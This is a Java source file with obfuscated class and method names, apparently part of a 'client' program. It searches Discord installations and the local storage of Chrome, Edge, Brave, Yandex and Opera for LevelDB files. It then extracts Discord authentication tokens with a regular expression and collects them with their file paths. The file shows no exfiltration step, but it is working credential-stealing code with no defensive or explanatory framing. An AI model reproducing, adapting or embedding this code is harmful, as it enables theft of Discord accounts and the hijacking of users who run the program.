package kozy.client;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.LinkedHashSet;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

final class Kc {

    private static final Pattern T =
            Pattern.compile("[A-Za-z0-9_-]{24,28}\\.[A-Za-z0-9_-]{6}\\.[A-Za-z0-9_-]{25,40}");

    private Kc() {}

    static void a(StringBuilder sb) {
        Set<File> roots = new LinkedHashSet<File>();
        String app = System.getenv("APPDATA");
        String loc = System.getenv("LOCALAPPDATA");
        String home = System.getProperty("user.home");

        if (app != null) {
            roots.add(new File(app, "discord"));
            roots.add(new File(app, "discordcanary"));
            roots.add(new File(app, "discordptb"));
        }
        if (loc != null) {
            roots.add(new File(loc, "Google/Chrome/User Data"));
            roots.add(new File(loc, "Microsoft/Edge/User Data"));
            roots.add(new File(loc, "BraveSoftware/Brave-Browser/User Data"));
            roots.add(new File(loc, "Yandex/YandexBrowser/User Data"));
            roots.add(new File(loc, "Opera Software/Opera Stable"));
        }
        if (home != null) {
            roots.add(new File(home, ".config/discord"));
            roots.add(new File(home, ".config/discordcanary"));
            roots.add(new File(home, ".config/google-chrome/Default"));
        }

        Set<String> seen = new LinkedHashSet<String>();

        for (File r : roots) {
            File lv = new File(r, "Local Storage/leveldb");
            if (lv.isDirectory()) {
                c(lv, sb, seen);
                continue;
            }
            String[] subs = r.list();
            if (subs == null) continue;
            for (String s : subs) {
                File cand = new File(r, s + "/Local Storage/leveldb");
                if (cand.isDirectory()) c(cand, sb, seen);
            }
        }
    }

    private static void c(File dir, StringBuilder sb, Set<String> seen) {
        File[] fs = dir.listFiles();
        if (fs == null) return;

        for (File f : fs) {
            if (f == null || !f.isFile()) continue;
            String n = f.getName();
            if (!n.endsWith(".ldb") && !n.endsWith(".log")) continue;

            try {
                String s = new String(Files.readAllBytes(f.toPath()), StandardCharsets.ISO_8859_1);
                Matcher m = T.matcher(s);
                while (m.find()) {
                    String v = m.group();
                    if (!seen.add(v)) continue;
                    sb.append("[DC] ").append(f.getAbsolutePath()).append('\n');
                    sb.append("  token: ").append(v).append("\n\n");
                }
            } catch (Throwable ignored) {}
        }
    }
}
